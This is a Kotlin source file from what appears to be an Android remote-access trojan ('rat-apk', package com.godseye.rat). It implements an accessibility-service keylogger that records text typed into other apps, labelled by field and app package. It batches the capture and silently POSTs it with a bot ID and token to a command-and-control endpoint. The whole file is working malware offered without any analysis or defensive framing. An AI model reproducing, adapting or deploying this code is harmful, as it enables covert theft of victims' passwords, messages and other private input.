// language: Kotlin, file: rat-apk/app/src/main/java/com/godseye/rat/KeylogService.kt
package com.godseye.rat

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.AccessibilityServiceInfo
import android.content.Intent
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import org.json.JSONObject
import java.io.OutputStream
import java.net.HttpURLConnection
import java.net.URL
import java.util.concurrent.Executors
import java.util.concurrent.TimeUnit

class KeylogService : AccessibilityService() {

    companion object {
        @Volatile
        var instance: KeylogService? = null
            private set
    }

    private val exec      = Executors.newSingleThreadScheduledExecutor()
    private val buffer    = StringBuilder()
    private var lastPkg   = ""
    private var lastField = ""

    override fun onServiceConnected() {
        instance = this
        ScreenInteract.svc = this
        val info = AccessibilityServiceInfo().apply {
            eventTypes = AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED or
                         AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED or
                         AccessibilityEvent.TYPE_VIEW_FOCUSED or
                         AccessibilityEvent.TYPE_VIEW_TEXT_SELECTION_CHANGED
            feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC
            flags = AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS or
                    AccessibilityServiceInfo.FLAG_RETRIEVE_INTERACTIVE_WINDOWS
            notificationTimeout = 100
        }
        serviceInfo = info
        exec.scheduleAtFixedRate({ flush() }, 30, 30, TimeUnit.SECONDS)
    }

    override fun onUnbind(intent: Intent?): Boolean {
        instance = null
        return super.onUnbind(intent)
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        event ?: return
        val pkg = event.packageName?.toString() ?: ""

        val field: String = try {
            val src: AccessibilityNodeInfo? = event.source
            src?.viewIdResourceName ?: ""
        } catch (_: Throwable) { "" }

        when (event.eventType) {
            AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED -> {
                if (pkg != lastPkg) {
                    if (buffer.isNotEmpty()) flush()
                    lastPkg = pkg; lastField = ""
                }
            }
            AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED -> {
                val text = event.text.joinToString("")
                if (field != lastField) {
                    buffer.append(" [${field.substringAfterLast('/')}] ")
                    lastField = field
                }
                buffer.append(text)
                if (buffer.length > 2048) flush()
            }
            else -> {}
        }
    }

    override fun onInterrupt() {}

    override fun onDestroy() {
        instance = null
        ScreenInteract.svc = null
        exec.shutdown()
        flush()
        super.onDestroy()
    }

    private fun flush() {
        val text = synchronized(buffer) { val s = buffer.toString(); buffer.clear(); s }
        if (text.isBlank()) return
        Config.load(this)
        if (!Config.ready()) return
        val payload = JSONObject()
            .put("type", "keylog").put("pkg", lastPkg)
            .put("text", text).put("ts", System.currentTimeMillis())
            .put("bot", Config.botId).toString()
        Thread {
            try {
                val conn = URL("${Config.httpBase()}/api/bot/event").openConnection()
                           as HttpURLConnection
                conn.requestMethod = "POST"; conn.doOutput = true
                conn.connectTimeout = 8_000; conn.readTimeout = 8_000
                conn.setRequestProperty("Content-Type", "application/json")
                conn.setRequestProperty("X-Bot-Id", Config.botId)
                conn.setRequestProperty("X-Token",  Config.tokenHash)
                val out: OutputStream = conn.outputStream
                out.write(payload.toByteArray(Charsets.UTF_8)); out.flush()
                conn.responseCode; conn.disconnect()
            } catch (_: Throwable) {}
        }.start()
    }
}